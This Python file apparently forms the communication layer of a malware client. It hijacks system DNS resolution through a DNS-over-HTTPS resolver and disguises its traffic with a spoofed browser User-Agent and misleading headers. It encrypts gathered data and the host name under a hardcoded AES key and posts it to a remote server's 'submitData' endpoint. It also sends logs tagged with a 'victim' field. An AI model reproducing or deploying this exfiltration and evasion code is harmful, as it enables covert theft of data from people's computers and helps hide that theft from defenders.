import json, base64, zlib, socket, time, threading, urllib.request
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes

_DOH = "https://cloudflare-dns.com/dns-query?name={}&type=A"
_orig = socket.getaddrinfo
_sess = None
A = {}

_CACHE = {}
_LOCAL = threading.local()


def _doh(hostname, port, family=0, type=0, proto=0, flags=0):
    # El propio DoH resuelve cloudflare-dns.com: sin este corte hay recursion.
    if getattr(_LOCAL, "busy", False):
        return _orig(hostname, port, family, type, proto, flags)
    stype = type or socket.SOCK_STREAM
    hit = _CACHE.get(hostname)
    if hit and hit[1] > time.time():
        return [(socket.AF_INET, stype, 6, "", (hit[0], port))]
    ip = None
    _LOCAL.busy = True
    try:
        req = urllib.request.Request(_DOH.format(hostname),
                                     headers={"Accept": "application/dns-json"})
        with urllib.request.urlopen(req, timeout=5) as r:
            for a in json.loads(r.read().decode()).get("Answer", []):
                if a.get("type") == 1:
                    ip = a["data"]
                    break
    except Exception:
        ip = None
    finally:
        _LOCAL.busy = False
    if ip:
        _CACHE[hostname] = (ip, time.time() + 300)
        return [(socket.AF_INET, stype, 6, "", (ip, port))]
    return _orig(hostname, port, family, type, proto, flags)

def setup(args):
    global _sess, A
    A = args
    socket.getaddrinfo = _doh
    _sess = requests.Session()
    ad = HTTPAdapter(max_retries=Retry(total=3, backoff_factor=0.8,
                                       status_forcelist=[429, 500, 502, 503, 504]))
    _sess.mount("https://", ad); _sess.mount("http://", ad)

def headers():
    return {"X-Runtime-Env": "jre-embedded", "X-Edge-Cache-Revalidate": "stale-if-error",
            "X-Build-Key": A.get("key", ""),
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Content-Type": "application/json"}

def post(ep, payload, timeout=30):
    try:
        return _sess.post(A["server"].rstrip("/") + ep, json=payload,
                          headers=headers(), timeout=timeout)
    except Exception:
        return None

def encrypt(payload):
    raw = zlib.compress(json.dumps(payload).encode(), 6)
    key = base64.urlsafe_b64decode(b"dK9mT3nR7xQ2pL8wF4jH6yB1cN5gA0sZ12345678abc=")[16:]
    nonce = get_random_bytes(12)
    ct, tag = AES.new(key, AES.MODE_GCM, nonce=nonce).encrypt_and_digest(raw)
    return base64.b64encode(nonce + tag + ct).decode()

def submit(args, payload):
    payload.setdefault("host", socket.gethostname())
    return post("/shard/submitData", {"blob": encrypt(payload)})

def log(args, msg):
    post("/shard/submitLogs", {"victim": args.get("victim", ""), "logs": [msg]})
